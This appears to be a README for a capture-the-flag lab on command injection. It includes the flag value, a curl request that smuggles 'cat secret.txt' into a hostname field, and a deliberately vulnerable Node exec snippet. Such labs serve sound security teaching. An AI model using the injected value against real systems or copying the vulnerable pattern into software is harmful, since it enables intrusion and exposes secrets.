# Command Injection — Easy

**Category:** 06-injection
**Flag:** `FLAG{command_injection_easy_ok}`

## Objective

The lookup tool shells out to resolve a hostname. The hostname is
yours to write.

## Run

```bash
./run.sh   # port 14301
```

## Curl

```bash
curl -s -X POST http://localhost:14301/api/lookup \
  -H 'Content-Type: application/json' \
  -d '{"host":"localhost; cat secret.txt"}'
```

## The Bug

```js
const command = `getent hosts ${host}`;   // 🚨 raw string concatenation
exec(command, ...);                         // 🚨 runs through a real shell
```

A semicolon ends the lookup command and starts a second one — `exec()`
runs everything through `/bin/sh -c`, which happily chains commands
separated by `;`, `&&`, `|`, or a literal newline.
